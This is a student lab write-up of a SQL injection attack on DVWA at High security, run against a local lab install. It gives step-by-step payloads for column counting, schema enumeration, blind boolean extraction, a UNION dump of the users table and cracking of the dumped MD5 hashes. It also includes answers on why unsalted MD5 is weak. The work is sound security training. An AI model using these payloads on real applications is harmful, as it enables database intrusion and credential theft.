# Part C — DVWA SQL Injection (Security Level: High)

**Module:** DVWA → SQL Injection · **Security Level:** High
**Goal:** Fully compromise the authentication database using both non-blind (UNION-based) and purely blind (boolean-based) SQL Injection, without relying on raw database error messages.

**Repository:** https://github.com/AliNaqiKhan10/AST-Final-Lab (folder `PartC-DVWA-SQLi/`)

> ⚠️ **Scope:** All work was performed against a **local DVWA lab** (XAMPP, `http://127.0.0.1/DVWA`). These techniques must never be used on any external or live system.

## Lab environment

| Component | Value |
|-----------|-------|
| Web server | Apache (XAMPP) |
| DBMS | MariaDB 10.4.32 (`mariadb.org binary distribution`) |
| App | DVWA at `http://127.0.0.1/DVWA` |
| Login | `admin` / `password` |
| Security | **High** |
| SQLi URL | `/vulnerabilities/sqli/` (input set via `/vulnerabilities/sqli/session-input.php`) |

A reproducible transcript of every request is in [`evidence/live-injection-transcript.txt`](evidence/live-injection-transcript.txt); the driver script is [`evidence/sqli.sh`](evidence/sqli.sh).

---

## Stage 1 — Access mapping

**View Source (`high.php`):**

```php
$id = $_SESSION[ 'id' ];
$query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
$result = mysqli_query($GLOBALS["___mysqli_ston"], $query )
          or die( '<pre>Something went wrong.</pre>' );
```

**How input reaches the query at High vs Low/Medium:**

- **Low:** `id` arrives directly as a **GET parameter** on the same page and is concatenated straight into the query. The injection point and the result are in one request.
- **Medium:** `id` arrives as a **POST** value from a drop-down and is run through `mysqli_real_escape_string()`, so string-quote injection is blocked (only numeric injection is possible).
- **High:** `id` is submitted on a **separate page** (`session-input.php`) and stored in **`$_SESSION['id']`**. The vulnerable query runs on a *different* request that reads the session variable. The value is **not escaped**, but:
  - the injectable parameter is no longer a visible parameter on the results page (defeats naive scanners),
  - a `LIMIT 1` is appended, and
  - DB errors are swallowed by `die('Something went wrong.')` — **no verbose error output**.

So the attack is a **two-step flow**: (1) POST the payload to `session-input.php` to seed the session, then (2) GET `/vulnerabilities/sqli/` to execute it — and we have **no error oracle** to lean on.

---

## Stage 2 — Confirm injectability

| # | Query (value of `id`) | What it revealed |
|---|------------------------|------------------|
| 1 | `'` | Single quote alone → page returns nothing / "Something went wrong" → the quote breaks the SQL string, so input is **unsanitised**. |
| 2 | `1' AND '1'='1` | Always-true → returns **admin / admin** (the `user_id=1` row). |
| 3 | `1' AND '1'='2` | Always-false → **no row** returned. |

Rows 2 vs 3 give a clean **boolean oracle** (row shown = TRUE, no row = FALSE) that needs **no database error** — confirming injection a second way.

---

## Stage 3 — Determine the column count (ORDER BY)

| Query (`id`) | Result | Meaning |
|---|---|---|
| `1' ORDER BY 1 -- -` | row returned | column 1 exists |
| `1' ORDER BY 2 -- -` | row returned | column 2 exists |
| `1' ORDER BY 3 -- -` | error / no row | column 3 does **not** exist |

`ORDER BY n` makes the DB sort by the *n-th* output column; it fails the moment `n` exceeds the real count. → **The query returns exactly 2 columns.** This is faster and cleaner than blindly trying `UNION SELECT` with 1, 2, 3… columns.

---

## Stage 4 — Identify the back end

| Query (`id`) | Revealed |
|---|---|
| `' UNION SELECT @@version, @@version_comment #` | **10.4.32-MariaDB** / `mariadb.org binary distribution` |
| `' UNION SELECT database(), user() #` | current DB = **`dvwa`**, DB user = **`dvwa@localhost`** |

> **DBMS:** MariaDB (MySQL-compatible) · **Version:** 10.4.32 · **Current database:** `dvwa`

---

## Stage 5 — Enumerate the schema (information_schema)

**Tables in the current database:**
```
' UNION SELECT table_name, table_schema FROM information_schema.tables WHERE table_schema=database() #
```
→ `access_log`, `guestbook`, `security_log`, **`users`** (all in `dvwa`).

**Columns of the `users` table** (`0x7573657273` = the hex of `'users'`, used to avoid typing a quote inside the payload):
```
' UNION SELECT column_name, data_type FROM information_schema.columns
  WHERE table_schema=database() AND table_name=0x7573657273 #
```
→ `user_id` (int), `first_name` (varchar), `last_name` (varchar), **`user`** (varchar), **`password`** (varchar), `avatar`, `last_login`, `failed_login`, `role`, `account_enabled`.

The interesting columns are **`user`** and **`password`**.

---

## Stage 6 — Blind boolean extraction (no data, no error)

Target: the **length** and **first character** of the `admin` password hash, using only TRUE/FALSE page behaviour. (`0x61646d696e` = `'admin'`.)

| Query (`id`) | Response | Deduction |
|---|---|---|
| `1' AND LENGTH((SELECT password FROM users WHERE user=0x61646d696e))>16 -- -` | **TRUE** (row) | length > 16 |
| `1' AND LENGTH((SELECT password FROM users WHERE user=0x61646d696e))>32 -- -` | **FALSE** (no row) | length ≤ 32 |
| `1' AND LENGTH((SELECT password FROM users WHERE user=0x61646d696e))>31 -- -` | **TRUE** (row) | length > 31 |

> length > 31 **and** length ≤ 32 ⇒ **the admin hash is exactly 32 characters** (classic MD5 length).

First character of the hash:

| Query (`id`) | Response | Deduction |
|---|---|---|
| `1' AND SUBSTRING((SELECT password FROM users WHERE user=0x61646d696e),1,1)=0x35 -- -` | **TRUE** | 1st char = `5` |
| `1' AND SUBSTRING((SELECT password FROM users WHERE user=0x61646d696e),1,1)=0x34 -- -` | **FALSE** (control) | 1st char ≠ `4` |

Every answer came from a page that returned **only** a row or no row — **no data and no error text** was ever shown. The same loop (`>n` to binary-search the length, then `SUBSTRING(...,i,1)=0xHH` per position) extracts the whole hash character by character.

---

## Stage 7 — Full extraction (UNION-based dump)

```
' UNION SELECT user, password FROM users #
```
The `#` comments out the trailing `' LIMIT 1;`, so **all** rows are returned (not just one).

| user_id | username | password (MD5 hash) |
|--------:|----------|---------------------|
| 1 | admin   | `5f4dcc3b5aa765d61d8327deb882cf99` |
| 2 | gordonb | `e99a18c428cb38d5f260853678922e03` |
| 3 | 1337    | `8d3533d75ae2c3966d7e0d4fcc69216b` |
| 4 | pablo   | `0d107d09f5bbe40cade3de5c71e9e9b7` |
| 5 | smithy  | `5f4dcc3b5aa765d61d8327deb882cf99` |

---

## Stage 8 — Offline cracking

The hashes are **unsalted MD5**, so an online lookup service such as **CrackStation.net** resolves the common ones instantly. Each mapping below was additionally verified locally with `md5` (`md5("password") == 5f4dcc3b…`):

| username | hash | cracked plaintext | cracks easily? |
|----------|------|-------------------|----------------|
| admin   | `5f4dcc3b5aa765d61d8327deb882cf99` | **password** | ✅ instant |
| gordonb | `e99a18c428cb38d5f260853678922e03` | **abc123**   | ✅ instant |
| 1337    | `8d3533d75ae2c3966d7e0d4fcc69216b` | **charley**  | ✅ instant |
| pablo   | `0d107d09f5bbe40cade3de5c71e9e9b7` | **letmein**  | ✅ instant |
| smithy  | `5f4dcc3b5aa765d61d8327deb882cf99` | **password** | ✅ instant |

All five crack instantly because they are common dictionary words hashed with plain MD5. Note `admin` and `smithy` share the **same** hash — a direct consequence of there being **no salt** (identical passwords → identical hashes).

---

## Questions to Answer

**1. Why does High security change where your input is sent, and why does that matter for how you attack it?**
At Low the `id` is a GET parameter on the same page; at High it is POSTed to a separate page (`session-input.php`) and stashed in `$_SESSION['id']`, and the vulnerable query runs on a *later* request that reads that session value. This matters because (a) the injectable value is no longer a parameter on the results page, so point-and-shoot scanners and single-URL tampering miss it — you must script the two-step "set session → trigger query" flow; and (b) High appends `LIMIT 1` and suppresses DB errors (`die('Something went wrong.')`), so there is **no error-based oracle**, forcing you to rely on boolean behaviour and UNION reflection instead.

**2. What is the difference between the comment styles `--` and `#` in SQL? Which one worked here, and why?**
Both are single-line comments in MySQL/MariaDB. `#` comments to end-of-line with no special requirement. The SQL-standard `--` must be followed by **whitespace** (or a control char) to be treated as a comment in MySQL — hence the common form `-- -`. **Both worked** in this lab: I used `#` for the UNION payloads (shortest, and it is in the POST body so it is never mistaken for a URL fragment) and `-- -` for the boolean payloads. Each successfully truncated the trailing `' LIMIT 1;` so the rest of the original query was ignored.

**3. What does `information_schema` give you access to, and why is it useful during injection?**
`information_schema` is the DBMS's metadata catalogue — read-only views listing every database (`schemata`), table (`tables`), column (`columns`), data type, and privilege. During injection it lets you **enumerate the schema without guessing**: find which databases exist, which tables are in the current one, and the exact column names/types of a target table (here, that `users` has `user` and `password`). Without it you'd be blindly guessing table/column names.

**4. Why is UNION-based injection only possible once you know the exact column count?**
A `UNION` requires both the original `SELECT` and the appended `SELECT` to return the **same number of columns** (with compatible types); otherwise the DBMS raises *"The used SELECT statements have a different number of columns."* and returns nothing. So you must first learn that the original query yields **2** columns (via `ORDER BY`) before you can write `UNION SELECT c1, c2`. Supplying the wrong count just fails.

**5. Why did you need a blind technique at all in Stage 6, if UNION-based extraction was eventually possible in Stage 7?**
Blind boolean extraction is the technique that still works when the application returns **no data and no error** — only a difference in behaviour (a row vs no row). It does not depend on the query's output being reflected back to the page. UNION only worked here because DVWA happens to echo the `first_name`/`last_name` results; on many real targets that reflection is absent or filtered, and the boolean oracle is all you have. Demonstrating Stage 6 proves you can exfiltrate data character-by-character using pure true/false logic, independent of any output reflection.

**6. What hashing algorithm does DVWA use for passwords, and what makes it weak?**
DVWA stores passwords as **unsalted MD5**. It is weak because: MD5 is extremely **fast** (billions of guesses/second on a GPU), making brute-force and dictionary attacks trivial; it is **unsalted**, so identical passwords produce identical hashes (admin & smithy both `5f4dcc3b…`) and precomputed **rainbow tables / lookup sites** (CrackStation) resolve common passwords instantly; and MD5 is **cryptographically broken** (collision-prone) and was never designed for password storage. Secure storage uses a slow, salted, adaptive function such as **bcrypt, scrypt, or Argon2**.

---

## Deliverable checklist

- [x] Every query, in order, with a one-line explanation of what it revealed (Stages 2–7 above)
- [x] Full username + password-hash dump (Stage 7)
- [x] Cracked plaintext for ≥ 2 accounts (Stage 8 — all five cracked)
- [x] Written answers to all six questions
- [x] Both non-blind (UNION, Stages 4/5/7) and purely blind boolean (Stage 6) techniques
- [x] Reproducible transcript and driver script in `evidence/`
